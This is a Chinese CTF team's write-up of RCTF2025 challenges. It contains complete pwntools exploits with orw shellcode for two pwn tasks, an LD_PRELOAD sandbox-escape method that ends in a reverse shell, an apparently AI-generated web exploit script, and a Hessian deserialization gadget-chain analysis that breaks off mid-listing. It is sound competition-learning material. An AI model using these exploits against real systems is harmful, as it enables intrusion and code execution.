<!-- 来源：https://blog.xmcve.com/2025/11/18/RCTF2025-Writeup/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2025-11-18 -->
# RCTF2025 Writeup

> 赛事：2025RCTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2025/11/18/RCTF2025-Writeup/
> 发布日期：2025-11-18 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

本次 RCTF2025，我们 XMCVE-Polaris 战队排名第 16 。

| 排名 |

| 队伍 |

| 总分 |

| 11 |

| N0wayBack |

| 6367.56 |

| 12 |

| JNSEC |

| 6157.14 |

| 13 |

| Ph0t1n1a |

| 5475.99 |

| 14 |

| W&M |

| 5064.03 |

| 15 |

| _0xFFF_ |

| 5052 |

| 16 |

| XMCVE-Polaris |

| 5010.05 |

| 17 |

| Nepnep |

| 4589 |

| 18 |

| 有点调皮 |

| 4582.09 |

| 19 |

| V&N |

| 4556 |

| 20 |

| だから僕はCTFを辞めた |

| 4467.45 |

## PWN

### only

程序主要漏洞在 gift 函数内，但是我们如果想要进入 gift 函数 ，需要使我们输入的浮点数在内存中的 8 字节二进制表示，与 0xD0E0A0D0B0E0E0F 完全相等 。

这里我们可以使用 python 的 struct 模块来反向计算这个 double 值 。

在 gift 函数的选项一内，程序开辟了一个可读可写可执行的内存空间，并且在该内存空间的起始部分注入一些数据，经过调试发现，该数据的主要作用其实是对寄存器进行清空操作 ，清空了除去 RBP 和 RSP 之外的其他寄存器，程序还给我们提供了 10 字节的有限输入空间，但由于输入字节数有限，我们无法对目标 shellcode 进行直接构造，所以我们需要想办法拼凑出 read 函数的系统调用，来实现 shellcode 续写 。

pop 指令的字节开销很小，对常见寄存器的操作只需要一个字节，我们可以利用 pop 指令，将栈上的数据弹出到目标寄存器，刚好栈上也存储着我们可读可写可执行空间的地址，由于程序在空间内起始部分清空了寄存器，所以我们只需要控制好 rsi 、rdx 两个寄存器的值即可 ，成功调用 read 函数之后，因为我们构造的 read 函数的写入位置是在可读可写可执行的空间起始处，所以我们需要计算好输入位置到执行下一条指令的偏移，然后覆盖，注入新的 shellcode 即可 。

Exp

```python
from
 pwn 
import
*

from
 struct 
import
*

#p = process('./pwn')

p 
=
 remote
(
'101.245.98.115'
,
26100
)

context
(
arch
=
'amd64'
,
log_level
=
'debug'
,
os
=
'linux'
)

p
.
recvuntil
(
"3.exit\n"
)

p
.
sendline
(
"2"
)

p
.
recvuntil
(
"input:\n"
)

packed_bytes 
=
 struct
.
pack
(
'<Q'
,
 
0x0D0E0A0D0B0E0E0F
)

the_double 
=
 struct
.
unpack
(
'<d'
,
 packed_bytes
)
[
0
]

p
.
sendline
(
str
(
the_double
)
)

p
.
sendlineafter
(
'Make a choice:'
,
"1"
)

p
.
recvuntil
(
"your code:"
)

shellcode 
=
 
"""
pop rdx
pop rdx
pop rdx
pop rsi
pop rsi
pop rsi
syscall
"""

shellcode 
=
 asm
(
shellcode
)

p
.
send
(
shellcode
)

shellcode 
=
 asm
(

"""
push 0x67616c66
mov rdi,rsp
xor esi,esi
push 2
pop rax
syscall
mov rdi,rax
mov rsi,rsp
mov edx,0x100
xor eax,eax
syscall
mov edi,1
mov rsi,rsp
push 1
pop rax
syscall
"""

)

payload 
=
 
b'a'
*
0x32
 
+
 shellcode
p
.
send
(
payload
)

p
.
interactive
(
)
```

### only_rev

rev 版本将用户可以输入的字数从10字节减少到9字节，而且根据调试下来发现，在执行 rwx 区域代码时，该版本有多了对栈的操作

```nasm
add 
rsp
,
0x12345678

add 
rbp
,
0x12345678

/
/
 shellcode
sub 
rsp
,
0x12345678

sub 
rbp
,
0x12345678
```

此时的栈根本没有映射，没有办法执行对栈进行操作的指令 push\pop\call

在山海关大神的博客中找到这么一个解决办法 https://www.cnblogs.com/LynneHuan/p/17822153.html

当寄存器全0时，只需要执行一次 syscall ，就会把返回地址 rip 赋值给 rcx 寄存器， rcx 寄存器就会有 rwx 地址，然后再 mov rsi,rcx;mov dl,0xff;syscall ，就会 reread

所以九字节的构造如下

```nasm
syscall 
/
/
0f 
05

mov 
rsi
, 
rcx
 
/
/
48
 
89
 ce
mov 
dl
, 
0xff
 
/
/
b2 ff
syscall 
/
/
0f 
05
```

展示结果如下

syscall 执行之前

syscall 执行之后

reread 执行这一步需要调试观察最后 rsi/rcx 的值，首先要保证 orw 需要位于第二个 syscall 的下方。

之后就是构造 orw 的 shellcode ，这里还要注意之前提到的此时栈结构，所以就先把栈还原回去，然后执行 orw （其实后面的汇编是在编写时 vscode copilot 自动生成的）

```nasm
sub 
rbp
,
0x12345678

sub 
rsp
,
0x12345678

push 
0x67616c66

mov 
rdi
,
rsp

xor 
rsi
,
rsi

mov 
rax
,
2

syscall
mov 
rdi
,
rax

mov 
rsi
,
rsp

mov 
rdx
,
0x50

xor 
rax
,
rax

syscall
mov 
rdi
,
1

mov 
rsi
,
rsp

mov 
rdx
,
0x50

mov 
rax
,
1

syscall
```

最后是 exp

```python
#!/usr/bin/env python3

# -*- coding: utf-8 -*-

# @file: exp.py

# @author: fuchen

# @contact: MTM3MjIwMzYwQHFxLmNvbQ==

# @created: 2025-11-15

# @description: Pwn exploit template for CTF challenges

from
 pwn 
import
 
*

context
(
arch
=
'amd64'
,
 os
=
'linux'
,
 log_level
=
'debug'
)

LOCAL 
=
 
True

BINARY 
=
 
"./chal"

LIBC 
=
 
"./libc.so.6"

HOST 
=
 
"1.95.164.64"

PORT 
=
 
26000

def
 
setup
(
)
:

 
if
 LOCAL
:

 
return
 process
(
BINARY
)

 
else
:

 
return
 remote
(
HOST
,
 PORT
)

s 
=
 
lambda
 data 
:
p
.
send
(
data
)

sa 
=
 
lambda
 delim
,
data 
:
p
.
sendafter
(
delim
,
 data
)

sl 
=
 
lambda
 data 
:
p
.
sendline
(
data
)

sla 
=
 
lambda
 delim
,
data 
:
p
.
sendlineafter
(
delim
,
 data
)

r 
=
 
lambda
 num
=
4096
 
:
p
.
recv
(
num
)

ru 
=
 
lambda
 delims
,
 drop
=
False
 
:
p
.
recvuntil
(
delims
,
 drop
)

rl 
=
 
lambda
 
:
p
.
recvline
(
)

itr 
=
 
lambda
 
:
p
.
interactive
(
)

uu32 
=
 
lambda
 data 
:
u32
(
data
.
ljust
(
4
,
 
b'\0'
)
)

uu64 
=
 
lambda
 data 
:
u64
(
data
.
ljust
(
8
,
 
b'\0'
)
)

uu16 
=
 
lambda
 data 
:
u16
(
data
.
ljust
(
2
,
 
b'\0'
)
)

uu8 
=
 
lambda
 data 
:
u8
(
data
)

leak 
=
 
lambda
 name
,
addr 
:
log
.
success
(
f"
{
name
}
 = 
{
hex
(
addr
)
}
"
)

dbg 
=
 
lambda
 cmd
=
''
 
:
gdb
.
attach
(
p
,
 cmd
)

def
 
notes
(
)
:

 sla
(
b"3.exit\n"
,
b"1"
)

def
 
add
(
size
)
:

 sla
(
b"5.back\n"
,
b"1"
)

 sla
(
b"size:"
,
str
(
size
)
.
encode
(
)
)

def
 
delete
(
)
:

 sla
(
b"5.back\n"
,
b"2"
)

def
 
save
(
filename
)
:

 sla
(
b"5.back\n"
,
b"3"
)

 sl
(
b"filename: "
,
filename
)

def
 
edit
(
)
:

 sla
(
b"5.back\n"
,
b"4"
)

def
 
back
(
)
:

 sla
(
b"5.back\n"
,
b"4"
)

def
 
bookkeeping
(
)
:

 sla
(
b"3.exit\n"
,
b"2"
)

 sla
(
b"input:\n"
,
str
(
8.592564544313935e-246
)
.
encode
(
)
)

def
 
runcode
(
content
)
:

 sla
(
b"Make a choice:"
,
b"1"
)

 sa
(
b"your code:"
,
content
)

def
 
getcanary
(
)
:

 sla
(
b"Make a choice:"
,
b"2"
)

def
 
exploit
(
)
:

 
global
 p
 p 
=
 setup
(
)

 
 elf 
=
 ELF
(
BINARY
)

 libc 
=
 ELF
(
LIBC
)
 
if
 LIBC 
else
 
None

 
#dbg('b *$rebase(0x1a79)')

 
#pause()

 bookkeeping
(
)

 payload 
=
 
b"\x0f\x05\x48\x89\xce\xb2\xff\x0f\x05"

 runcode
(
payload
)

 orw 
=
 
'''
 sub rbp,0x12345678
 sub rsp,0x12345678
 push 0x67616c66
 mov rdi,rsp
 xor rsi,rsi
 mov rax,2
 syscall
 mov rdi,rax
 mov rsi,rsp
 mov rdx,0x50
 xor rax,rax
 syscall
 mov rdi,1
 mov rsi,rsp
 mov rdx,0x50
 mov rax,1
 syscall
 '''

 shellcode 
=
 
b"\x48\x89\xce\xb2\xff\x0f\x05"
 
+
 asm
(
orw
)

 sleep
(
1
)

 sl
(
shellcode
)

 
#pause()

 
 itr
(
)

if
 __name__ 
==
 
"__main__"
:

 
 
try
:

 exploit
(
)

 
except
 Exception 
as
 e
:

 log
.
error
(
f"Exploit failed: 
{
e
}
"
)

 
if
 
'p'
 
in
 
globals
(
)
:

 p
.
close
(
)

 
raise
```

## WEB

### RootKB

首先本地开个环境，发现在 /admin/tool 处存在python代码执行，但是在沙箱环境下

调试启动之后成功执行返回 2

沙箱环境下的限制是没有 /bin/sh ，以及一些黑名单，如system,exec,eval等等，且需要提权才可以读取/root/flag

目前可以做到列目录 os.listdir("/") ，但是可读写只能在沙盒目录下 /opt/maxkb-app/sandbox

我们发现这个目录下有一个sandbox.so文件

我们审计源码，尤其是2.3.0->2.3.1变化的部分，新增了一处

```diff
@@ -188,6 +194,9 @@ exec({dedent(code)!a})

 
 self.user,

 
 ],

 
 'cwd': self.sandbox_path,

+
 'env': {

+
 'LD_PRELOAD': f'{self.sandbox_path}/sandbox.so',

+
 },

 
 'transport': 'stdio',

 
 }

 
 else:

@@ -204,6 +213,9 @@ exec({dedent(code)!a})

 
 file.write(_code)

 
 os.system(f"chown {self.user}:root {exec_python_file}")

 
 kwargs = {'cwd': BASE_DIR}

+
 kwargs['env'] = {

+
 'LD_PRELOAD': f'{self.sandbox_path}/sandbox.so',

+
 }

 
 subprocess_result = subprocess.run(

 
 ['su', '-s', python_directory, '-c', "exec(open('" + exec_python_file + "').read())", self.user],

 
 text=True,
```

可以看到，假使我们可以覆盖sandbox.so，就可以打LD_PRELOAD劫持，且是高权限了

至于反弹shell的.so文件的编译生成，这里就不提了

```python
def
 
payload
(
)
:

 
import
 base64
 
import
 os
 malicious_so_b64
=
"xxxx"

 malicious_data 
=
 base64
.
b64decode
(
malicious_so_b64
)

 
with
 
open
(
"/opt/maxkb-app/sandbox/sandbox.so"
,
 
"wb"
)
 
as
 f
:

 f
.
write
(
malicious_data
)
 
 
return
 
"sandbox.so replaced successfully"
```

成功替换之后 os.popen("") 即可触发反弹shell

cat /root/flag 即可

### photographer

看到别人上线20分钟秒了就觉得ai能出了，用trae的gpt5-high直接就问出来了

然后就让AI搓一个exp就行了

这道题目的exp如下

```python
# path: exploit.py

import
 sys
,
 re
,
 uuid
,
 base64
,
 io
,
 requests

def
 
get
(
url
,
 s
)
:

 r 
=
 s
.
get
(
url
,
 allow_redirects
=
True
)

 r
.
raise_for_status
(
)

 
return
 r
.
text

def
 
post
(
url
,
 s
,
 data
=
None
,
 files
=
None
)
:

 r 
=
 s
.
post
(
url
,
 data
=
data
,
 files
=
files
)

 r
.
raise_for_status
(
)

 
return
 r

def
 
b64png
(
)
:

 
return
 base64
.
b64decode
(
'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR4nGMAAQAABQABDQottAAAAABJRU5ErkJggg=='
)

def
 
extract_csrf_from_register
(
html
)
:

 m 
=
 re
.
search
(
r'name="csrf_token"\s+value="([^"]+)"'
,
 html
)

 
return
 m
.
group
(
1
)

def
 
extract_csrf_from_settings
(
html
)
:

 m 
=
 re
.
search
(
r"const csrfToken = '([^']+)'"
,
 html
)

 
return
 m
.
group
(
1
)

def
 
register
(
base
,
 s
)
:

 html 
=
 get
(
base 
+
 
'/register'
,
 s
)

 token 
=
 extract_csrf_from_register
(
html
)

 email 
=
 
f'
{
uuid
.
uuid4
(
)
.
hex
[
:
8]
}
@example.com'

 data 
=
 
{

 
'username'
:
 
'user'
 
+
 uuid
.
uuid4
(
)
.
hex
[
:
6
]
,

 
'email'
:
 email
,

 
'password'
:
 
'Passw0rd!'
,

 
'confirm_password'
:
 
'Passw0rd!'
,

 
'csrf_token'
:
 token
 
}

 r 
=
 post
(
base 
+
 
'/api/register'
,
 s
,
 data
=
data
)

 j 
=
 r
.
json
(
)

 
if
 
not
 j
.
get
(
'success'
)
:

 
raise
 RuntimeError
(
'register failed: '
 
+
 
str
(
j
)
)

 
return
 email

def
 
upload_photo
(
base
,
 s
)
:

 png 
=
 b64png
(
)

 f 
=
 io
.
BytesIO
(
png
)

 files 
=
 
[
(
'photos[]'
,
 
(
'x.png'
,
 f
,
 
'-1'
)
)
]

 r 
=
 post
(
base 
+
 
'/api/photos/upload'
,
 s
,
 files
=
files
)

 j 
=
 r
.
json
(
)

 
if
 
not
 j
.
get
(
'success'
)
 
or
 
not
 j
.
get
(
'photos'
)
:

 
raise
 RuntimeError
(
'upload failed: '
 
+
 
str
(
j
)
)

 
return
 j
[
'photos'
]
[
0
]
[
'id'
]

def
 
set_background
(
base
,
 s
,
 photo_id
)
:

 html 
=
 get
(
base 
+
 
'/settings'
,
 s
)

 token 
=
 extract_csrf_from_settings
(
html
)

 data 
=
 
{
'photo_id'
:
 photo_id
,
 
'csrf_token'
:
 token
}

 r 
=
 post
(
base 
+
 
'/api/user/background'
,
 s
,
 data
=
data
)

 j 
=
 r
.
json
(
)

 
if
 
not
 j
.
get
(
'success'
)
:

 
raise
 RuntimeError
(
'set background failed: '
 
+
 
str
(
j
)
)

def
 
get_flag
(
base
,
 s
)
:

 r 
=
 s
.
get
(
base 
+
 
'/superadmin.php'
)

 
if
 r
.
status_code 
==
 
200
:

 
return
 r
.
text
.
strip
(
)

 
raise
 RuntimeError
(
'flag fetch failed, status: '
 
+
 
str
(
r
.
status_code
)
)

def
 
main
(
)
:

 base 
=
 sys
.
argv
[
1
]
 
if
 
len
(
sys
.
argv
)
 
>
 
1
 
else
 
'http://1.95.160.41:26000/'

 s 
=
 requests
.
Session
(
)

 register
(
base
,
 s
)

 pid 
=
 upload_photo
(
base
,
 s
)

 set_background
(
base
,
 s
,
 pid
)

 flag 
=
 get_flag
(
base
,
 s
)

 
print
(
flag
)

if
 __name__ 
==
 
'__main__'
:

 main
(
)
```

### maybe_easy

```java
//

// Source code recreated from a .class file by IntelliJ IDEA

// (powered by FernFlower decompiler)

//

package
 
com
.
rctf
.
server
.
controller
;

import
 
com
.
rctf
.
server
.
tool
.
HessianFactory
;

import
 
org
.
springframework
.
stereotype
.
Controller
;

import
 
org
.
springframework
.
web
.
bind
.
annotation
.
RequestMapping
;

import
 
org
.
springframework
.
web
.
bind
.
annotation
.
RequestParam
;

@Controller

public
 
class
 
RCTFController
 
{

 
@RequestMapping
(
{
"/hello"
}
)

 
public
 
String
 
hello
(
@RequestParam
(
name 
=
 
"data"
,
required 
=
 
false
)
 
String
 data
)
 
throws
 
Exception
 
{

 
Object
 obj 
=
 
HessianFactory
.
deserialize
(
data
)
;

 
return
 
"hello"
;

 
}

}
```

一个简单的hessian反序列化

发现调用了自己实现的HessianFactory

发现使用了白名单

```java
static
 
{

 
WHITE_PACKAGES
.
add
(
"com.rctf.server.tool."
)
;

 
WHITE_PACKAGES
.
add
(
"java.util."
)
;

 
WHITE_PACKAGES
.
add
(
"org.apache.commons.logging."
)
;

 
WHITE_PACKAGES
.
add
(
"org.springframework.beans."
)
;

 
WHITE_PACKAGES
.
add
(
"org.springframework.jndi."
)
;

}
```

发现出题人自定义的一个类

```java
//

// Source code recreated from a .class file by IntelliJ IDEA

// (powered by FernFlower decompiler)

//

package
 
com
.
rctf
.
server
.
tool
;

import
 
java
.
io
.
Serializable
;

import
 
java
.
lang
.
reflect
.
InvocationHandler
;

import
 
java
.
lang
.
reflect
.
Method
;

import
 
java
.
lang
.
reflect
.
Proxy
;

public
 
class
 
Maybe
 
extends
 
Proxy
 
implements
 
Comparable
<
Object
>
,
 
Serializable
 
{

 
public
 
Maybe
(
InvocationHandler
 h
)
 
{

 
super
(
h
)
;

 
}

 
public
 
int
 
compareTo
(
Object
 o
)
 
{

 
try
 
{

 
Method
 method 
=
 
Comparable
.
class
.
getMethod
(
"compareTo"
,
 
Object
.
class
)
;

 
Object
 result 
=
 
this
.
h
.
invoke
(
this
,
 method
,
 
new
 
Object
[
]
{
o
}
)
;

 
return
 
(
Integer
)
result
;

 
}
 
catch
 
(
Throwable
 e
)
 
{

 
throw
 
new
 
RuntimeException
(
e
)
;

 
}

 
}

}
```

这个类是可以被treemap进行触发compareTo触发其他类的动态代理的

使用n1ght_codeql搭建数据库

编写查询语句

```java
/**
 * @name Empty block
 * @kind problem
 * @problem.severity warning
 * @id java/example/empty-block
 */

import
 
java

import
 
libs
.
Source

import
 
libs
.
DangerousMethods

class
 
InvokerHandler
 
extends
 
Class
 
{

 
InvokerHandler
(
)
 
{

 
this
.
getASupertype
*
(
)
.
getQualifiedName
(
)
 
=
 
"java.lang.reflect.InvocationHandler"
 and
 
(

 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"java.util.+"
)
 or
 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"org.apache.commons.logging.+"
)
 or
 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"org.springframework.beans.+"
)
 or
 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"org.springframework.jndi.+"
)

 
)

 
}

}

class
 
HessianObjectFactory
 
extends
 
Method
 
{

 
HessianObjectFactory
(
)
 
{

 
// this.getASupertype*().getQualifiedName() = "org.springframework.beans.factory.ObjectFactory"

 
this
.
getName
(
)
 
=
 
"getObject"
 and
 
this
.
hasNoParameters
(
)
 and
 
(

 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"java.util.+"
)
 or
 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"org.apache.commons.logging.+"
)
 or
 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"org.springframework.beans.+"
)
 or
 
this
.
getQualifiedName
(
)
.
regexpMatch
(
"org.springframework.jndi.+"
)

 
)

 
}

}

// from HessianObjectFactory i, DangerousMethod m

// where i.calls(m)

// select i

from 
DangerousMethod
 m
select m
,
 m
.
getName
(
)
```

发现了

```java
private
 
static
 
class
 
ObjectFactoryDelegatingInvocationHandler
 
implements
 
InvocationHandler
,
 
Serializable
 
{

 
private
 
final
 
ObjectFactory
<
?
>
 objectFactory
;

 
ObjectFactoryDelegatingInvocationHandler
(
ObjectFactory
<
?
>
 objectFactory
)
 
{

 
this
.
objectFactory 
=
 objectFactory
;

 
}

 
public
 
Object
 
invoke
(
Object
 proxy
,
 
Method
 method
,
 
Object
[
]
 args
)
 
throws
 
Throwable
 
{

 
switch
 
(
method
.
getName
(
)
)
 
{

 
case
 
"equals"
:

 
return
 proxy 
==
 args
[
0
]
;

 
case
 
"hashCode"
:

 
return
 
System
.
identityHashCode
(
proxy
)
;

 
case
 
"toString"
:

 
return
 
this
.
objectFactory
.
toString
(
)
;

 
default
:

 
try
 
{

 
return
 method
.
invoke
(
this
.
objectFactory
.
getObject
(
)
,
 args
)
;

 
}
 
catch
 
(
InvocationTargetException
 ex
)
 
{

 
throw
 ex
.
getTargetException
(
)
;

 
}

 
}

 
}

}
```

发现了这个类

调用了实现了这个接口的getObject

```java
//

// Source code recreated from a .class file by IntelliJ IDEA

// (powered by FernFlower decompiler)

//

package
 
org
.
springframework
.
beans
.
factory
;

import
 
org
.
springframework
.
beans
.
BeansException
;

@FunctionalInterface

public
 
interface
 
ObjectFactory
<
T
>
 
{

 
T
 
getObject
(
)
 
throws
 
BeansException
;

}
```

这个时候使用第二个查询语句就发现了

```java
//

// Source code recreated from a .class file by IntelliJ IDEA

// (powered by FernFlower decompiler)

//

package
 
org
.
springframework
.
beans
.
factory
.
config
;

import
 
java
.
io
.
Serializable
;

import
 
org
.
springframework
.
beans
.
BeansException
;

import
 
org
.
springframework
.
beans
.
factory
.
BeanFactory
;

import
 
org
.
springframework
.
beans
.
factory
.
ObjectFactory
;

import
 
org
.
springframework
.
lang
.
Nullable
;

import
 
org
.
springframework
.
util
.
Assert
;

public
 
class
 
ObjectFactoryCreatingFactoryBean
 
extends
 
AbstractFactoryBean
<
ObjectFactory
<
Object
>
>
 
{

 
@Nullable

 
private
 
String
 targetBeanName
;

 
public
 
void
 
setTargetBeanName
(
String
 targetBeanName
)
 
{

 
this
.
targetBeanName 
=
 targetBeanName
;

 
}

 
public
 
void
 
afterPropertiesSet
(
)
 
throws
 
Exception
 
{

 
Assert
.
hasText
(
this
.
targetBeanName
,
 
"Property 'targetBeanName' is required"
)
;

 
super
.
afterPropertiesSet
(
)
;

 
}

 
public
 
Class
<
?
>
 
getObjectType
(
)
 
{

 
return
 
ObjectFactory
.
class
;

 
}

 
protected
 
ObjectFactory
<
Object
>
 
createInstance
(
)
 
{

 
BeanFactory
 beanFactory 
=
 
this
.
getBeanFactory
(
)
;

 
Assert
.
state
(
beanFactory 
!=
 
null
,
 
"No BeanFactory available"
)
;

 
Assert
.
state
(
this
.
targetBeanName 
!=
 
null
,
 
"No target bean name specified"
)
;

 
return
 
new
 
TargetBeanObjectFactory
(
beanFactory
,
 
this
.
targetBeanName
)
;

 
}

 
private
 
static
 
class
 
TargetBeanObjectFactory
 
implements
 
ObjectFactory
<
Object
>
,
 
Serializable
 
{

 
private
 
final
 
BeanFactory
 beanFactory
;

 
private
 
final
 
String
 targetBeanName
;

 
public
 
TargetBeanObjectFactory
(
BeanFactory
 beanFactory
,
 
String
 targetBeanName
)
 
{

 
this
.
beanFactory 
=
 beanFactory
;

 
this
.
targetBeanName 
=
 targetBeanName
;

 
}

 
public
 
Object
 
getObject
(
)
 
throws
 
BeansException
 
{

 
return
 
this
.
beanFactory
.
getBean
(
this
.
targetBeanName
)
;

 
}

 
}

}
```

这里面调用了实现了BeanFactory接口的getBean

这时候codeql编写语句就发现了

```java
//

// Source code recreated from a .class file by IntelliJ IDEA

// (powered by FernFlower decompiler)

//

package
 
org
.
springframework
.
jndi
.
support
;

import
 
java
.
util
.
Collections
;

import
 
java
.
util
.
HashMap
;

import
 
java
.
util
.
HashSet
;

import
 
java
.
util
.
Map
;

import
 
java
.
util
.
Set
;

import
 
javax
.
naming
.
NameNotFoundException
;

import
 
javax
.
naming
.
NamingException
;

import
 
org
.
springframework
.
beans
.
BeansException
;

import
 
org
.
springframework
.
beans
.
factory
.
BeanDefinitionStoreException
;

import
 
org
.
springframework
.
beans
.
factory
.
BeanFactory
;

import
 
org
.
springframework
.
beans
.
factory
.
BeanNotOfRequiredTypeException
;

import
 
org
.
springframework
.
beans
.
factory
.
NoSuchBeanDefinitionException
;

import
 
org
.
springframework
.
beans
.
factory
.
NoUniqueBeanDefinitionException
;

import
 
org
.
springframework
.
beans
.
factory
.
ObjectProvider
;

import
 
org
.
springframework
.
core
.
ResolvableType
;

import
 
org
.
springframework
.
jndi
.
JndiLocatorSupport
;

import
 
org
.
springframework
.
jndi
.
TypeMismatchNamingException
;

import
 
org
.
springframework
.
lang
.
Nullable
;

public
 
class
 
SimpleJndiBeanFactory
 
extends
 
JndiLocatorSupport
 
implements
 
BeanFactory
 
{

 
private
 
final
 
Set
<
String
>
 shareableResources 
=
 
new
 
HashSet
(
)
;

 
private
 
final
 
Map
<
String
,
 
Object
>
 singletonObjects 
=
 
new
 
HashMap
(
)
;

 
private
 
final
 
Map
<
String
,
 
Class
<
?
>
>
 resourceTypes 
=
 
new
 
HashMap
(
)
;

 
public
 
SimpleJndiBeanFactory
(
)
 
{

 
this
.
setResourceRef
(
true
)
;

 
}

 
public
 
void
 
addShareableResource
(
String
 shareableResource
)
 
{

 
this
.
shareableResources
.
add
(
shareableResource
)
;

 
}

 
public
 
void
 
setShareableResources
(
String
.
.
.
 shareableResources
)
 
{

 
Collections
.
addAll
(
this
.
shareableResources
,
 shareableResources
)
;

 
}

 
public
 
Object
 
getBean
(
String
 name
)
 
throws
 
BeansException
 
{

 
return
 
this
.
getBean
(
name
,
 
Object
.
class
)
;

 
}

 
public
 
<
T
>
 
T
 
getBean
(
String
 name
,
 
Class
<
T
>
 requiredType
)
 
throws
 
BeansException
 
{

 
try
 
{

 
return
 
(
T
)
(
this
.
isSingleton
(
name
)
 
?
 
this
.
doGetSingleton
(
name
,
 requiredType
)
 
:
 
this
.
lookup
(
name
,
 requiredType
)
)
;

 
}
 
catch
 
(
NameNotFoundException
 var4
)
 
{

 
throw
 
new
 
NoSuchBeanDefinitionException
(
name
,
 
"not found in JNDI environment"
)
;

 
}
 
catch
 
(
TypeMismatchNamingException
 ex
)
 
{

 
throw
 
new
 
BeanNotOfRequiredTypeException
(
name
,
 ex
.
getRequiredType
(
)
,
 ex
.
getActualType
(
)
)
;

 
}
 
catch
 
(
NamingException
 ex
)
 
{

 
throw
 
new
 
BeanDefinitionStoreException
(
"JNDI environment"
,
 name
,
 
"JNDI lookup failed"
,
 ex
)
;

 
}

 
}

 
public
 
Object
 
getBean
(
String
 name
,
 
@Nullable
 
Object
.
.
.
 args
)
 
throws
 
BeansException
 
{

 
if
 
(
args 
!=
 
null
)
 
{

 
throw
 
new
 
UnsupportedOperationException
(
"SimpleJndiBeanFactory does not support explicit bean creation arguments"
)
;

 
}
 
else
 
{

 
return
 
this
.
getBean
(
name
)
;

 
}

 
}

 
public
 
<
T
>
 
T
 
getBean
(
Class
<
T
>
 requiredType
)
 
throws
 
BeansException
 
{

 
return
 
(
T
)
this
.
getBean
(
requiredType
.
getSimpleName
(
)
,
 requiredType
)
;

 
}

 
public
 
<
T
>
 
T
 
getBean
(
Class
<
T
>
 requiredType
,
 
@Nullable
 
Object
.
.
.
 args
)
 
throws
 
BeansException
 
{

 
if
 
(
args 
!=
 
null
)
 
{

 
throw
 
new
 
UnsupportedOperationException
(
"SimpleJndiBeanFactory does not support explicit bean creation arguments"
)
;

 
}
 
else
 
{

 
return
 
(
T
)
this
.
getBean
(
requiredType
)
;

 
}

 
}

 
public
 
<
T
>
 
ObjectProvider
<
T
>
 
getBeanProvider
(
final
 
Class
<
T
>
 requiredType
)
 
{

 
return
 
new
 
ObjectProvider
<
T
>
(
)
 
{

 
public
 
T
 
getObject
(
)
 
throws
 
BeansException
 
{

 
return
 
(
T
)
SimpleJndiBeanFactory
.
this
.
getBean
(
requiredType
)
;

 
}

 
public
 
T
 
getObject
(
Object
.
.
.
 args
)
 
throws
 
BeansException
 
{

 
return
 
(
T
)
SimpleJndiBeanFactory
.
this
.
getBean
(
requiredType
,
 args
)
;

 
}

 
@Nullable

 
public
 
T
 
getIfAvailable
(
)
 
throws
 
BeansException
 
{

 
try
 
{

 
return
 
(
T
)
SimpleJndiBeanFactory
.
this
.
getBean
(
requiredType
)
;

 
}
 
catch
 
(
NoUniqueBeanDefinitionException
 ex
)
 
{

 
throw
 ex
;

 
}
 
catch
 
(
NoSuchBeanDefinitionException
 var3
)
 
{

 
return
 
null
;

 
}

 
}

 
@Nullable

 
public
 
T
 
getIfUnique
(
)
 
throws
 
BeansException
 
{

 
try
 
{

 
return
 
(
T
)
SimpleJndiBeanFactory
.
this
.
getBean
(
requiredType
)
;

 
}
 
catch
 
(
NoSuchBeanDefinitionException
 var2
)
 
{

 
return
 
null
;

 
}

 
}

 
}
;

 
}

 
public
 
<
T
>
 
ObjectProvider
<
T
>
 
getBeanProvider
(
ResolvableType
 requiredType
)
 
{

 
throw
 
new
 
UnsupportedOperationException
(
"SimpleJndiBeanFactory does not support resolution by ResolvableType"
)
;

 
}

 
public
 
boolean
 
containsBean
(
String
 name
)
 
{

 
if
 
(
!
this
.
singletonObjects
.
containsKey
(
name
)
 
&&
 
!
this
.
resourceTypes
.
containsKey
(
name
)
)
 
{

 
try
 
{

 
this
.
doGetType
(
name
)
;

 
return
 
true
;

 
}
 
catch
 
(
NamingException
 var3
)
 
{

 
return
 
false
;

 
}

 
}
 
else
 
{

 
return
 
true
;

 
}

 
}

 
public
 
boolean
 
isSingleton
(
String
 name
)
 
throws
 
NoSuchBeanDefinitionException
 
{

 
return
 
this
.
shareableResources
.
contains
(
name
)
;

 
}

 
public
 
boolean
 
isPrototype
(
String
 name
)
 
throws
 
NoSuchBeanDefinitionException
 
{

 
return
 
!
this
.
shareableResources
.
contains
(
name
)
;

 
}

 
public
 
boolean
 
isTypeMatch
(
String
 name
,
 
ResolvableType
 typeToMatch
)
 
throws
 
NoSuchBeanDefinitionException
 
{

 
Class
<
?
>
 type 
=
 
this
.
getType
(
name
)
;

 
return
 type 
!=
 
null
 
&&
 typeToMatch
.
isAssignableFrom
(
type
)
;

 
}

 
public
 
boolean
 
isTypeMatch
(
String
 name
,
 
@Nullable
 
Class
<
?
>
 typeToMatch
)
 
throws
 
NoSuchBeanDefinitionException
 
{

 
Class
<
?
>
 type 
=
 
this
.
getType
(
name
)
;

 
return
 typeToMatch 
==
 
null
 
||
 type 
!=
 
null
 
&&
 typeToMatch
.
isAssignableFrom
(
type
)
;

 
}

 
@Nullable

 
public
 
Class
<
?
>
 
getType
(
String
 name
)
 
throws
 
NoSuchBeanDefinitionException
 
{

 
return
 
this
.
getType
(
name
,
 
true
)
;

 
}

 
@Nullable

 
public
 
Class
<
?
>
 
getType
(
String
 name
,
 
boolean
 allowFactoryBeanInit
)
 
throws
 
NoSuchBeanDefinitionException
 
{

 
try
 
{

 
return
 
this
.
doGetType
(
name
)
;

 
}
 
catch
 
(
NameNotFoundException
 var4
)
 
{

 
throw
 
new
 
NoSuchBeanDefinitionException
(
name
,
 
"not found in JNDI environment"
)
;

 
}
 
catch
 
(
NamingException
 var5
)
 
{

 
return
 
null
;

 
}

 
}

 
public
 
String
[
]
 
